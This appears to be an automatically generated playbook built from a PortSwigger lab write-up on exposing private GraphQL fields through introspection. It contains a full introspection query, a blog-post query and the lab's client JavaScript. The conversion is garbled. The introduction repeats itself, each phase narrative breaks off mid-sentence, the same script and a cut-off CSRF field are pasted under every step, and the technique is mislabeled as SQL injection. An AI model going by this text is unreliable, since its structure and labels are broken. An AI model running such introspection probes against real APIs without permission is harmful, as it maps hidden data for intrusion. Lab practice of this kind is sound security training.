# Accidental exposure of private GraphQL fields

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-64D32ECBB591227D`
> Repository: siunam321/CTF-Writeups
> Original path: Portswigger-Labs/Testing-GraphQL-APIs/GraphQL-2/README.md
> Source: https://github.com/siunam321/CTF-Writeups/blob/da3d58ac75cd60100efc9c824c55750688cd238e/Portswigger-Labs/Testing-GraphQL-APIs/GraphQL-2/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `sql_injection`
**Platform:** Unknown
**Difficulty:** 

## Description

Welcome to my another writeup! In this Portswigger Labs lab, you'll learn: Discovering private GraphQL field using introspection! Without further ado, let's dive in. Overall difficulty for me (From 1-10 stars): ★☆☆☆☆☆☆☆☆☆

## Concept

Welcome to my another writeup! In this Portswigger Labs lab, you'll learn: Discovering private GraphQL field using introspection! Without further ado, let's dive in. Overall difficulty for me (From 1-10 stars): ★☆☆☆☆☆☆☆☆☆

## Objective

Reproduce the documented solution for Accidental exposure of private GraphQL fields and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Exploitation
- Exploitation (command 2)
- Exploitation (command 3)

## Tools

burpsuite

## Phases

### exploitation: Exploitation

Home page: In here, we can view some blog posts. View source page: In the index page, 2 JavaScript files were imported, and executed function displayContent(). In /resources/js/blogSummaryGql.js, we can find a GraphQL query: /resources/js/gqlUtil.js: In here, we can see that the GraphQL API endpoint is at /graphql/v1. Burp Suite HTTP history: When we go to the index page, it'll fetch all blog posts data via a GraphQL query getAllBlogPosts. Query: Now, we can try to probe for introspection: As yo

Documented artifact:
query getBlogSummaries {
    getAllBlogPosts {
        image
        title
        summary
        id
    }
}

**Expected:** [...]

displayContent('/post', 'postId')
[...]
...
const OPERATION_NAME = 'getBlogSummaries';

const QUERY = `
query ${OPERATION_NAME} {
    getAllBlogPosts {
        image
        title
        summary
        id
    }
}`;
[...]
...
[...]
const sendQuery = (query, onGet, onErrors, onException) => {
    fetch(
            '/graphql/v1',
            {
                method: 'POST',
                headers: {
                    "Content-Type": "application/json",
                    "Accept": "application/json"
                },
                body: JSON.stringify(query)
            }
        )
        .then(response => response.json())
        .then(response => {
            const errors = response['errors'];
            if (errors) {
                onErrors(...errors);
            } else {
                onGet(response['data']);
            }
        })
        .catch(onException);
};
...
[...]

    
        <input required type="hidden" name="csrf" value="6HnVro05GmcsWYiCpvYr

### exploitation: Exploitation (command 2)

Home page: In here, we can view some blog posts. View source page: In the index page, 2 JavaScript files were imported, and executed function displayContent(). In /resources/js/blogSummaryGql.js, we can find a GraphQL query: /resources/js/gqlUtil.js: In here, we can see that the GraphQL API endpoint is at /graphql/v1. Burp Suite HTTP history: When we go to the index page, it'll fetch all blog posts data via a GraphQL query getAllBlogPosts. Query: Now, we can try to probe for introspection: As yo

Documented artifact:
query {
    __schema{<REDACTED_FLAG>}
}

**Expected:** [...]

displayContent('/post', 'postId')
[...]
...
const OPERATION_NAME = 'getBlogSummaries';

const QUERY = `
query ${OPERATION_NAME} {
    getAllBlogPosts {
        image
        title
        summary
        id
    }
}`;
[...]
...
[...]
const sendQuery = (query, onGet, onErrors, onException) => {
    fetch(
            '/graphql/v1',
            {
                method: 'POST',
                headers: {
                    "Content-Type": "application/json",
                    "Accept": "application/json"
                },
                body: JSON.stringify(query)
            }
        )
        .then(response => response.json())
        .then(response => {
            const errors = response['errors'];
            if (errors) {
                onErrors(...errors);
            } else {
                onGet(response['data']);
            }
        })
        .catch(onException);
};
...
[...]

    
        <input required type="hidden" name="csrf" value="6HnVro05GmcsWYiCpvYr

### exploitation: Exploitation (command 3)

Home page: In here, we can view some blog posts. View source page: In the index page, 2 JavaScript files were imported, and executed function displayContent(). In /resources/js/blogSummaryGql.js, we can find a GraphQL query: /resources/js/gqlUtil.js: In here, we can see that the GraphQL API endpoint is at /graphql/v1. Burp Suite HTTP history: When we go to the index page, it'll fetch all blog posts data via a GraphQL query getAllBlogPosts. Query: Now, we can try to probe for introspection: As yo

```graphql
query IntrospectionQuery {
    __schema {
        queryType {
            name
        }
        mutationType {
            name
        }
        subscriptionType {
            name
        }
        types {
         ...FullType
        }
        directives {
            name
            description
            args {
                ...InputValue
        }
        }
    }
}

fragment FullType on __Type {
    kind
    name
    description
    fields(includeDeprecated: true) {
        name
        description
        args {
            ...InputValue
        }
        type {
            ...TypeRef
        }
        isDeprecated
        deprecationReason
    }
    inputFields {
        ...InputValue
    }
    interfaces {
        ...TypeRef
    }
    enumValues(includeDeprecated: true) {
        name
        description
        isDeprecated
        deprecationReason
    }
    possibleTypes {
        ...TypeRef
    }
}

fragment InputValue on __InputValue {
    name
    description
    type {
        ...TypeRef
    }
    defaultValue
}

fragment TypeRef on __Type {
    kind
    name
    ofType {
        kind
        name
        ofType {
            kind
            name
            ofType {
                kind
                name
            }
        }
    }
}
```

**Expected:** [...]

displayContent('/post', 'postId')
[...]
...
const OPERATION_NAME = 'getBlogSummaries';

const QUERY = `
query ${OPERATION_NAME} {
    getAllBlogPosts {
        image
        title
        summary
        id
    }
}`;
[...]
...
[...]
const sendQuery = (query, onGet, onErrors, onException) => {
    fetch(
            '/graphql/v1',
            {
                method: 'POST',
                headers: {
                    "Content-Type": "application/json",
                    "Accept": "application/json"
                },
                body: JSON.stringify(query)
            }
        )
        .then(response => response.json())
        .then(response => {
            const errors = response['errors'];
            if (errors) {
                onErrors(...errors);
            } else {
                onGet(response['data']);
            }
        })
        .catch(onException);
};
...
[...]

    
        <input required type="hidden" name="csrf" value="6HnVro05GmcsWYiCpvYr

## Source

- Repository: `siunam321/CTF-Writeups`
- Path: `Portswigger-Labs/Testing-GraphQL-APIs/GraphQL-2/README.md`
- Commit: `da3d58ac75cd60100efc9c824c55750688cd238e`
- URL: https://github.com/siunam321/CTF-Writeups/blob/da3d58ac75cd60100efc9c824c55750688cd238e/Portswigger-Labs/Testing-GraphQL-APIs/GraphQL-2/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
